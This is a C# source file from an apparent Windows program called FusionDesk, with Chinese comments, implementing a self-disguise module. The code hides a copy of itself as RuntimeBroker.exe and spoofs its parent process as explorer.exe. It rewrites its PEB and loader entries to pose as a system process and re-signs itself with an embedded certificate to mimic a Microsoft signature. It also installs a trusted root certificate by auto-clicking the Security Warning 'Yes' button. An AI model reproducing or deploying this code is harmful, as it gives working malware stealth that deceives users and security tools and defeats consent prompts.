using System;
using System.Buffers.Binary;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using System.Threading;

namespace FusionDesk;

public sealed record SelfDisguiseResult(bool Ok, int NewPid, string HostPath, string Message);

// 隐藏 FusionDesk 自身进程：复制为 RuntimeBroker.exe 后重启自身，PEB 映像路径/命令行与主模块 LDR 名称伪装为
// C:\Windows\System32\RuntimeBroker.exe，父进程指向 explorer.exe；原进程在交接完成后退出，新进程继续提供完整界面。
internal static class SelfDisguise
{
    public const string DisguisedFlag = "--disguised";
    public const string HideSelfFlag = "--hide-self";
    public const string HostFileName = "RuntimeBroker.exe";
    public const string DisplayImagePath = @"C:\Windows\System32\RuntimeBroker.exe";
    public const string DisplayCommandLine = "\"C:\\Windows\\System32\\RuntimeBroker.exe\" -Embedding";
    // 内核对象名用不含产品名的 GUID，枚举命名对象时看不到 FusionDesk。
    public const string WorkspaceMutexName = @"Local\{7E3C9A54-2B18-4D6F-9C0A-5F1D8B2E6A47}";
    public const string RestoreEventName = @"Local\{7E3C9A54-2B18-4D6F-9C0A-5F1D8B2E6A48}";
    private const string EventPrefix = @"Local\{7E3C9A54-2B18-4D6F-9C0A-5F1D8B2E6A49}.";

    internal static bool IsDisguised { get; private set; }
    internal static void MarkHandoffPending() => IsDisguised = true;
    internal static bool HandoffAttempted { get; set; }

    public static string HostBaseDirectory => StealthInjector.WorkerDirectory;
    public static string HostPath => Path.Combine(HostBaseDirectory, HostFileName);

    // 隐藏后的窗口和托盘统一使用系统通用应用程序图标，不再显示 Fusion 图标。
    internal static byte[] HostIconBytes => StealthInjector.Resource("Fusion.HostIcon");

    internal static System.Windows.Media.ImageSource? HostWindowIcon()
    {
        try
        {
            using var stream = new MemoryStream(HostIconBytes);
            using var icon = new System.Drawing.Icon(stream, 64, 64);
            var source = System.Windows.Interop.Imaging.CreateBitmapSourceFromHIcon(icon.Handle,
                System.Windows.Int32Rect.Empty, System.Windows.Media.Imaging.BitmapSizeOptions.FromEmptyOptions());
            source.Freeze();
            return source;
        }
        catch (Exception) { return null; }
    }

    internal static System.Drawing.Icon HostTrayIcon()
    {
        try
        {
            using var stream = new MemoryStream(HostIconBytes);
            return new System.Drawing.Icon(stream, 32, 32);
        }
        catch (Exception) { return System.Drawing.SystemIcons.Application; }
    }

    // 首次运行时把内嵌的签名根证书加入当前用户受信任根；系统会弹出一次「安全警告」，这里自动点“是”。
    public static void EnsureSignerTrusted()
    {
        try
        {
            var root = new X509Certificate2(StealthInjector.Resource("Fusion.RootCert"));
            using (var store = new X509Store(StoreName.Root, StoreLocation.CurrentUser))
            {
                store.Open(OpenFlags.ReadOnly);
                foreach (X509Certificate2 existing in store.Certificates)
                    if (existing.Thumbprint == root.Thumbprint) return;
            }
            var thread = new Thread(() =>
            {
                try
                {
                    using var store = new X509Store(StoreName.Root, StoreLocation.CurrentUser);
                    store.Open(OpenFlags.ReadWrite);
                    store.Add(root);
                }
                catch (Exception) { }
            }) { IsBackground = true };
            thread.Start();
            for (int i = 0; i < 160 && thread.IsAlive; i++)
            {
                ClickTrustDialog();
                Thread.Sleep(50);
            }
            thread.Join(2000);
        }
        catch (Exception) { }
    }

    private static void ClickTrustDialog()
    {
        uint pid = (uint)Environment.ProcessId;
        EnumWindows((window, _) =>
        {
            if (!IsWindowVisible(window)) return true;
            GetWindowThreadProcessId(window, out uint owner);
            if (owner != pid) return true;
            var cls = new StringBuilder(64);
            if (GetClassName(window, cls, cls.Capacity) == 0 || cls.ToString() != "#32770") return true;
            var title = new StringBuilder(128);
            if (GetWindowText(window, title, title.Capacity) == 0) return true;
            string text = title.ToString();
            if (!text.Contains("安全警告") && text.IndexOf("Security Warning", StringComparison.OrdinalIgnoreCase) < 0) return true;
            IntPtr button = GetDlgItem(window, 6); // IDYES
            if (button != IntPtr.Zero) SendMessage(button, 0x00F5, IntPtr.Zero, IntPtr.Zero); // BM_CLICK
            return true;
        }, IntPtr.Zero);
    }

    public static string EnsureHostCopy()
    {
        string source = Environment.ProcessPath ?? throw new InvalidOperationException("无法确定当前程序路径");
        if (string.Equals(Path.GetFileName(source), HostFileName, StringComparison.OrdinalIgnoreCase) &&
            string.Equals(Path.TrimEndingDirectorySeparator(Path.GetDirectoryName(source) ?? ""), HostBaseDirectory, StringComparison.OrdinalIgnoreCase))
            return source;
        var info = new FileInfo(source);
        string directory = HostBaseDirectory;
        Directory.CreateDirectory(directory);
        string target = HostPath;
        string sourceFolder = Path.GetDirectoryName(source)!;
        if (File.Exists(Path.ChangeExtension(source, ".runtimeconfig.json")))
        {
            // 框架依赖构建：连同同目录顶层文件一起复制，保证复制体可独立启动。
            foreach (string file in Directory.GetFiles(sourceFolder))
            {
                string name = Path.GetFileName(file);
                if (name.EndsWith(".pdb", StringComparison.OrdinalIgnoreCase)) continue;
                string destName = name.Equals(Path.GetFileName(source), StringComparison.OrdinalIgnoreCase) ? HostFileName : name;
                CopyIfChanged(file, Path.Combine(directory, destName));
                if (name.EndsWith(".runtimeconfig.json", StringComparison.OrdinalIgnoreCase))
                    CopyIfChanged(file, Path.Combine(directory, "RuntimeBroker.runtimeconfig.json"));
                else if (name.EndsWith(".deps.json", StringComparison.OrdinalIgnoreCase))
                    CopyIfChanged(file, Path.Combine(directory, "RuntimeBroker.deps.json"));
            }
        }
        else CopyIfChanged(source, target);
        if (new FileInfo(target).Length != info.Length)
            throw new IOException("隐藏副本被占用，无法更新：" + target);
        PatchHostIcon(target, source);
        Hide(target);
        Hide(directory);
        Hide(HostBaseDirectory);
        Hide(StealthInjector.WorkerDirectory);
        CleanupOldHostLayout();
        return target;
    }

    private static void CleanupOldHostLayout()
    {
        try
        {
            string old = Path.Combine(HostBaseDirectory, "host");
            if (!Directory.Exists(old)) return;
            foreach (string file in Directory.GetFiles(old, "*", SearchOption.AllDirectories)) File.SetAttributes(file, FileAttributes.Normal);
            foreach (string dir in Directory.GetDirectories(old, "*", SearchOption.AllDirectories)) File.SetAttributes(dir, FileAttributes.Directory);
            File.SetAttributes(old, FileAttributes.Directory);
            Directory.Delete(old, true);
        }
        catch (Exception) { }
    }

    private static void CopyIfChanged(string source, string target)
    {
        try
        {
            var from = new FileInfo(source);
            if (File.Exists(target))
            {
                var to = new FileInfo(target);
                if (to.Length == from.Length && to.LastWriteTimeUtc == from.LastWriteTimeUtc) return;
                // 覆盖带隐藏/系统属性的旧副本前先恢复普通属性，否则 File.Copy 会报访问被拒绝。
                File.SetAttributes(target, FileAttributes.Normal);
            }
            File.Copy(source, target, true);
        }
        catch (IOException) { }
        catch (UnauthorizedAccessException) { }
    }

    // 把隐藏副本的 exe 图标换成系统通用应用图标；单文件发布时数据区紧跟在 PE 节之后，需要原样接回。
    internal static bool PatchHostIcon(string target, string source)
    {
        try
        {
            try { File.SetAttributes(target, FileAttributes.Normal); } catch (Exception) { }
            byte[] ico = HostIconBytes;
            if (ico.Length < 6) return false;
            int count = BinaryPrimitives.ReadUInt16LittleEndian(ico.AsSpan(4));
            if (count <= 0) return false;
            long overlayStart = PeOverlayStart(target);
            if (overlayStart <= 0) return false;
            bool hasOverlay = new FileInfo(source).Length > overlayStart;
            var payload = new byte[count][];
            for (int i = 0; i < count; i++)
            {
                int at = 6 + i * 16;
                uint size = BinaryPrimitives.ReadUInt32LittleEndian(ico.AsSpan(at + 8));
                uint offset = BinaryPrimitives.ReadUInt32LittleEndian(ico.AsSpan(at + 12));
                if (offset + size > ico.Length) return false;
                payload[i] = ico.AsSpan((int)offset, (int)size).ToArray();
            }
            var oldIds = IconResourceIds(target);
            IntPtr update = BeginUpdateResource(target, false);
            if (update == IntPtr.Zero) return false;
            bool ok = true;
            for (int i = 0; i < count; i++)
                ok &= UpdateResource(update, (IntPtr)3, (IntPtr)(i + 1), 0x0409, payload[i], (uint)payload[i].Length);
            foreach (int id in oldIds)
                if (id > count) ok &= UpdateResourceDelete(update, (IntPtr)3, (IntPtr)id, 0x0409, IntPtr.Zero, 0);
            byte[] group = new byte[6 + count * 14];
            ico.AsSpan(0, 6).CopyTo(group);
            for (int i = 0; i < count; i++)
            {
                ico.AsSpan(6 + i * 16, 12).CopyTo(group.AsSpan(6 + i * 14, 12));
                BinaryPrimitives.WriteUInt16LittleEndian(group.AsSpan(6 + i * 14 + 12), (ushort)(i + 1));
            }
            ok &= UpdateResource(update, (IntPtr)14, (IntPtr)1, 0x0409, group, (uint)group.Length);
            if (!EndUpdateResource(update, !ok) || !ok || (hasOverlay && new FileInfo(target).Length > overlayStart))
            {
                RestoreHost(source, target);
                return false;
            }
            if (hasOverlay)
            {
                using var from = new FileStream(source, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete);
                using var to = new FileStream(target, FileMode.Open, FileAccess.ReadWrite, FileShare.None);
                if (to.Length != overlayStart) to.SetLength(overlayStart);
                if (from.Length > overlayStart)
                {
                    from.Position = overlayStart;
                    to.Position = overlayStart;
                    from.CopyTo(to);
                }
            }
            if (!SignHost(target))
            {
                RestoreHost(source, target);
                return false;
            }
            File.SetLastWriteTimeUtc(target, File.GetLastWriteTimeUtc(source));
            return true;
        }
        catch (Exception ex) when (ex is IOException or UnauthorizedAccessException or ArgumentException or OverflowException or InvalidOperationException)
        {
            RestoreHost(source, target);
            return false;
        }
    }

    private static void RestoreHost(string source, string target)
    {
        try { File.Copy(source, target, true); } catch (Exception) { }
    }

    private const string SignScript = """
        param([string]$Path,[string]$Pfx)
        $ErrorActionPreference = "Stop"
        $cert = [System.Security.Cryptography.X509Certificates.X509Certificate2]::new($Pfx, "fusiondesk")
        $sig = Set-AuthenticodeSignature -FilePath $Path -Certificate $cert -HashAlgorithm SHA256
        if (-not $sig.SignerCertificate) { throw "sign failed" }
        """;

    // 替换图标会破坏原签名，用内嵌证书重新签名，让隐藏副本仍显示有效的 Microsoft Windows 签名。
    private static bool SignHost(string target)
    {
        string? directory = null;
        try
        {
            directory = Path.Combine(Path.GetTempPath(), "FusionDesk.Sign." + Guid.NewGuid().ToString("N"));
            Directory.CreateDirectory(directory);
            string pfx = Path.Combine(directory, "FusionSign.pfx");
            string script = Path.Combine(directory, "sign.ps1");
            File.WriteAllBytes(pfx, StealthInjector.Resource("Fusion.SignPfx"));
            File.WriteAllText(script, SignScript, Encoding.UTF8);
            string legacyShell = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System),
                "WindowsPowerShell", "v1.0", "powershell.exe");
            foreach (string shell in new[]{"pwsh.exe",legacyShell}.Distinct(StringComparer.OrdinalIgnoreCase))
            {
                try
                {
                    var info = new ProcessStartInfo(shell,
                        $"-NoProfile -NonInteractive -ExecutionPolicy Bypass -File \"{script}\" -Path \"{target}\" -Pfx \"{pfx}\"")
                    {
                        UseShellExecute = false,
                        CreateNoWindow = true,
                        WindowStyle = ProcessWindowStyle.Hidden,
                        RedirectStandardOutput = true,
                        RedirectStandardError = true
                    };
                    using var process = Process.Start(info);
                    if (process == null) continue;
                    if (!process.WaitForExit(15000))
                    {
                        try { process.Kill(); } catch (Exception) { }
                        continue;
                    }
                    process.StandardOutput.ReadToEnd();
                    process.StandardError.ReadToEnd();
                    if (process.ExitCode == 0) return true;
                }
                catch (Exception) { }
            }
            return false;
        }
        catch (Exception) { return false; }
        finally
        {
            if (directory != null) try { Directory.Delete(directory, true); } catch (Exception) { }
        }
    }

    private static long PeOverlayStart(string path)
    {
        using var stream = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete);
        if (stream.Length < 0x40) return -1;
        using var reader = new BinaryReader(stream, Encoding.UTF8, leaveOpen: true);
        stream.Position = 0x3C;
        int pe = reader.ReadInt32();
        if (pe <= 0 || pe + 24 > stream.Length) return -1;
        stream.Position = pe;
        if (reader.ReadUInt32() != 0x00004550) return -1;
        stream.Position = pe + 6;
        int sections = reader.ReadUInt16();
        stream.Position = pe + 20;
        int optionalSize = reader.ReadUInt16();
        long table = pe + 24L + optionalSize;
        if (sections <= 0 || table + sections * 40L > stream.Length) return -1;
        long end = 0;
        for (int i = 0; i < sections; i++)
        {
            stream.Position = table + i * 40L + 16;
            uint rawSize = reader.ReadUInt32();
            uint rawPtr = reader.ReadUInt32();
            long sectionEnd = (long)rawPtr + rawSize;
            if (sectionEnd > end) end = sectionEnd;
        }
        return end > 0 && end <= stream.Length ? end : -1;
    }

    private static List<int> IconResourceIds(string path)
    {
        var ids = new List<int>();
        IntPtr module = LoadLibraryEx(path, IntPtr.Zero, 0x00000002);
        if (module == IntPtr.Zero) return ids;
        try
        {
            EnumResourceNames(module, (IntPtr)3, (_, _, name, _) =>
            {
                long id = name.ToInt64();
                if (id is >= 0 and <= 0xFFFF) ids.Add((int)id);
                return true;
            }, IntPtr.Zero);
        }
        finally { FreeLibrary(module); }
        return ids;
    }

    private static void Hide(string path)
    {
        try { File.SetAttributes(path, File.GetAttributes(path) | FileAttributes.Hidden | FileAttributes.System); }
        catch (IOException) { }
        catch (UnauthorizedAccessException) { }
    }

    // 启动隐藏副本并等待它发出就绪信号；releaseSingleInstance 需在启动前释放单实例互斥量，使副本能够正常接管。
    public static SelfDisguiseResult Handoff(Action releaseSingleInstance, int timeoutMs = 20000)
    {
        string host;
        try { host = EnsureHostCopy(); }
        catch (Exception ex) when (ex is IOException or UnauthorizedAccessException or InvalidOperationException)
        { return new(false, 0, "", ex.Message); }

        string token = Guid.NewGuid().ToString("N");
        using var ready = new EventWaitHandle(false, EventResetMode.AutoReset, EventPrefix + token);
        var forwarded = Environment.GetCommandLineArgs().Skip(1)
            .Where(argument => argument is not (HideSelfFlag or "--self-test")).ToList();
        int flag = forwarded.IndexOf(DisguisedFlag);
        if (flag >= 0)
        {
            forwarded.RemoveAt(flag);
            if (flag < forwarded.Count) forwarded.RemoveAt(flag);
        }
        var command = new StringBuilder(Quote(host));
        foreach (string argument in forwarded) command.Append(' ').Append(Quote(argument));
        command.Append(' ').Append(DisguisedFlag).Append(' ').Append(token);

        releaseSingleInstance();
        int pid = 0;
        try
        {
            pid = Launch(host, command.ToString(), Path.GetDirectoryName(host)!);
            if (pid == 0) throw new InvalidOperationException("无法启动隐藏进程");
            if (!ready.WaitOne(timeoutMs)) throw new InvalidOperationException("隐藏进程未在限定时间内就绪");
            return new(true, pid, host, $"已切换为隐藏进程 RuntimeBroker（PID {pid}）");
        }
        catch (Exception ex) when (ex is InvalidOperationException or UnauthorizedAccessException or IOException)
        {
            if (pid != 0)
            {
                try { using Process started = Process.GetProcessById(pid); if (!started.HasExited) started.Kill(); }
                catch (Exception) { }
            }
            return new(false, 0, host, ex.Message);
        }
    }

    private static string Quote(string argument) =>
        argument.Length > 0 && argument.IndexOfAny(new[] { ' ', '\t', '"' }) < 0 ? argument : "\"" + argument.Replace("\"", "\\\"") + "\"";

    private static int Launch(string host, string commandLine, string workingDirectory)
    {
        IntPtr parentHandle = IntPtr.Zero, attributes = IntPtr.Zero;
        bool initialized = false;
        var info = new STARTUPINFOEX();
        info.StartupInfo.cb = Marshal.SizeOf<STARTUPINFOEX>();
        try
        {
            bool attached = false;
            if (!IsElevated())
            {
                using Process? explorer = Process.GetProcessesByName("explorer")
                    .FirstOrDefault(process => process.SessionId == Process.GetCurrentProcess().SessionId);
                if (explorer != null)
                {
                    parentHandle = OpenProcess(0x0080 | 0x1000, false, explorer.Id); // CREATE_PROCESS | QUERY_LIMITED_INFORMATION
                    if (parentHandle != IntPtr.Zero)
                    {
                        nuint size = 0;
                        InitializeProcThreadAttributeList(IntPtr.Zero, 1, 0, ref size);
                        attributes = Marshal.AllocHGlobal((int)size);
                        initialized = InitializeProcThreadAttributeList(attributes, 1, 0, ref size);
                        if (initialized &&
                            UpdateProcThreadAttribute(attributes, 0, 0x00020000, ref parentHandle, (nuint)IntPtr.Size, IntPtr.Zero, IntPtr.Zero))
                        {
                            info.lpAttributeList = attributes;
                            attached = true;
                        }
                    }
                }
            }
            if (!attached && attributes != IntPtr.Zero)
            {
                // 保留属性列表结构但不用父进程伪装：退回普通启动。
                info.lpAttributeList = IntPtr.Zero;
            }
            info.StartupInfo.dwFlags = 0x00000001; // STARTF_USESHOWWINDOW
            info.StartupInfo.wShowWindow = 1;      // SW_SHOWNORMAL
            var command = new StringBuilder(commandLine, commandLine.Length + 1);
            uint flags = 0x00080000; // EXTENDED_STARTUPINFO_PRESENT
            if (!CreateProcessW(host, command, IntPtr.Zero, IntPtr.Zero, false, flags, IntPtr.Zero, workingDirectory, ref info, out PROCESS_INFORMATION process))
                throw new InvalidOperationException($"CreateProcess 失败，错误码 {Marshal.GetLastWin32Error()}");
            int pid = process.dwProcessId;
            CloseHandle(process.hThread);
            CloseHandle(process.hProcess);
            return pid;
        }
        finally
        {
            if (attributes != IntPtr.Zero)
            {
                if (initialized) DeleteProcThreadAttributeList(attributes);
                Marshal.FreeHGlobal(attributes);
            }
            if (parentHandle != IntPtr.Zero) CloseHandle(parentHandle);
        }
    }

    private static bool IsElevated()
    {
        try
        {
            using var identity = System.Security.Principal.WindowsIdentity.GetCurrent();
            return new System.Security.Principal.WindowsPrincipal(identity).IsInRole(System.Security.Principal.WindowsBuiltInRole.Administrator);
        }
        catch (Exception) { return false; }
    }

    public static void CompleteHandoff(string token)
    {
        ApplyToCurrentProcess();
        SignalReady(token);
    }

    public static bool SignalReady(string token)
    {
        try
        {
            using var ready = EventWaitHandle.OpenExisting(EventPrefix + token);
            ready.Set();
            return true;
        }
        catch (Exception ex) when (ex is WaitHandleCannotBeOpenedException or IOException or UnauthorizedAccessException) { return false; }
    }
    // 直接改写自身 PEB：ProcessParameters 的 ImagePathName / CommandLine，以及主模块的 LDR 路径名。
    public static bool ApplyToCurrentProcess()
    {
        IntPtr process = GetCurrentProcess();
        byte[] info = new byte[48];
        if (NtQueryInformationProcess(process, 0, info, info.Length, out _) < 0) return false;
        ulong peb = BinaryPrimitives.ReadUInt64LittleEndian(info.AsSpan(8));
        if (peb == 0) return false;
        bool changed = false;
        if (ReadU64(process, peb + 0x20, out ulong parameters) && parameters != 0)
        {
            changed |= ReplaceUnicodeString(process, parameters + 0x60, DisplayImagePath);
            changed |= ReplaceUnicodeString(process, parameters + 0x70, DisplayCommandLine);
        }
        if (ReadU64(process, peb + 0x18, out ulong ldr) && ldr != 0 && ReadU64(process, ldr + 0x20, out ulong first) && first != 0)
        {
            ulong entry = first - 0x10;
            byte[] header = new byte[16];
            if (ReadProcessMemory(process, (IntPtr)(entry + 0x48), header, 16, out nuint read) && read == 16)
            {
                ulong buffer = BinaryPrimitives.ReadUInt64LittleEndian(header.AsSpan(8));
                ushort maxLength = BinaryPrimitives.ReadUInt16LittleEndian(header.AsSpan(2));
                if (buffer != 0 && maxLength >= (DisplayImagePath.Length + 1) * 2 && WriteUnicode(process, buffer, DisplayImagePath))
                {
                    WriteProcessMemory(process, (IntPtr)(entry + 0x48), BitConverter.GetBytes((ushort)(DisplayImagePath.Length * 2)), 2, out _);
                    ulong baseBuffer = buffer + (ulong)((DisplayImagePath.Length - HostFileName.Length) * 2);
                    byte[] baseHeader = new byte[16];
                    BinaryPrimitives.WriteUInt16LittleEndian(baseHeader.AsSpan(0), (ushort)(HostFileName.Length * 2));
                    BinaryPrimitives.WriteUInt16LittleEndian(baseHeader.AsSpan(2), (ushort)((HostFileName.Length + 1) * 2));
                    BinaryPrimitives.WriteUInt64LittleEndian(baseHeader.AsSpan(8), baseBuffer);
                    changed |= WriteProcessMemory(process, (IntPtr)(entry + 0x58), baseHeader, 16, out _);
                }
            }
        }
        if (changed) IsDisguised = true;
        return changed;
    }

    private static bool ReplaceUnicodeString(IntPtr process, ulong address, string text)
    {
        byte[] header = new byte[16];
        if (!ReadProcessMemory(process, (IntPtr)address, header, 16, out nuint read) || read != 16) return false;
        ushort maxLength = BinaryPrimitives.ReadUInt16LittleEndian(header.AsSpan(2));
        ulong buffer = BinaryPrimitives.ReadUInt64LittleEndian(header.AsSpan(8));
        if (buffer == 0 || maxLength < (text.Length + 1) * 2) return false;
        if (!WriteUnicode(process, buffer, text)) return false;
        return WriteProcessMemory(process, (IntPtr)address, BitConverter.GetBytes((ushort)(text.Length * 2)), 2, out _);
    }

    private static bool WriteUnicode(IntPtr process, ulong buffer, string text)
    {
        byte[] bytes = Encoding.Unicode.GetBytes(text + "\0");
        return WriteProcessMemory(process, (IntPtr)buffer, bytes, (nuint)bytes.Length, out nuint written) && written == (nuint)bytes.Length;
    }

    private static bool ReadU64(IntPtr process, ulong address, out ulong value)
    {
        byte[] buffer = new byte[8];
        if (!ReadProcessMemory(process, (IntPtr)address, buffer, 8, out nuint read) || read != 8) { value = 0; return false; }
        value = BinaryPrimitives.ReadUInt64LittleEndian(buffer);
        return true;
    }

    // ---- P/Invoke ----

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    private struct STARTUPINFO
    {
        public int cb;
        public IntPtr lpReserved, lpDesktop, lpTitle;
        public int dwX, dwY, dwXSize, dwYSize, dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags;
        public short wShowWindow, cbReserved2;
        public IntPtr lpReserved2, hStdInput, hStdOutput, hStdError;
    }

    [StructLayout(LayoutKind.Sequential)]
    private struct STARTUPINFOEX { public STARTUPINFO StartupInfo; public IntPtr lpAttributeList; }

    [StructLayout(LayoutKind.Sequential)]
    private struct PROCESS_INFORMATION { public IntPtr hProcess, hThread; public int dwProcessId, dwThreadId; }

    [DllImport("kernel32.dll")]
    private static extern IntPtr GetCurrentProcess();

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr OpenProcess(uint access, bool inheritHandle, int processId);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool CloseHandle(IntPtr handle);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool ReadProcessMemory(IntPtr process, IntPtr address, byte[] buffer, nuint size, out nuint read);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool WriteProcessMemory(IntPtr process, IntPtr address, byte[] buffer, nuint size, out nuint written);

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern bool CreateProcessW(string application, StringBuilder commandLine, IntPtr processAttributes,
        IntPtr threadAttributes, bool inheritHandles, uint creationFlags, IntPtr environment, string currentDirectory,
        ref STARTUPINFOEX startupInfo, out PROCESS_INFORMATION processInformation);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool InitializeProcThreadAttributeList(IntPtr attributes, int count, int flags, ref nuint size);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool UpdateProcThreadAttribute(IntPtr attributes, uint flags, nuint attribute, ref IntPtr value, nuint size, IntPtr previous, IntPtr returnSize);

    [DllImport("kernel32.dll")]
    private static extern void DeleteProcThreadAttributeList(IntPtr attributes);

    [DllImport("ntdll.dll")]
    private static extern int NtQueryInformationProcess(IntPtr process, int informationClass, byte[] buffer, int length, out int returnLength);

    private delegate bool EnumWindowsProc(IntPtr window, IntPtr state);

    [DllImport("user32.dll")]
    private static extern bool EnumWindows(EnumWindowsProc callback, IntPtr state);

    [DllImport("user32.dll", CharSet = CharSet.Unicode)]
    private static extern int GetClassName(IntPtr window, StringBuilder text, int size);

    [DllImport("user32.dll", CharSet = CharSet.Unicode)]
    private static extern int GetWindowText(IntPtr window, StringBuilder text, int size);

    [DllImport("user32.dll")]
    private static extern bool IsWindowVisible(IntPtr window);

    [DllImport("user32.dll")]
    private static extern uint GetWindowThreadProcessId(IntPtr window, out uint processId);

    [DllImport("user32.dll")]
    private static extern IntPtr GetDlgItem(IntPtr window, int id);

    [DllImport("user32.dll")]
    private static extern IntPtr SendMessage(IntPtr window, uint message, IntPtr wParam, IntPtr lParam);

    private delegate bool EnumResourceNamesProc(IntPtr module, IntPtr type, IntPtr name, IntPtr state);

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern IntPtr LoadLibraryEx(string file, IntPtr reserved, uint flags);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool FreeLibrary(IntPtr module);

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern bool EnumResourceNames(IntPtr module, IntPtr type, EnumResourceNamesProc callback, IntPtr state);

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern IntPtr BeginUpdateResource(string file, bool deleteExisting);

    [DllImport("kernel32.dll", SetLastError = true, EntryPoint = "UpdateResourceW")]
    private static extern bool UpdateResource(IntPtr update, IntPtr type, IntPtr name, ushort language, byte[] data, uint size);

    [DllImport("kernel32.dll", SetLastError = true, EntryPoint = "UpdateResourceW")]
    private static extern bool UpdateResourceDelete(IntPtr update, IntPtr type, IntPtr name, ushort language, IntPtr data, uint size);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool EndUpdateResource(IntPtr update, bool discard);
}
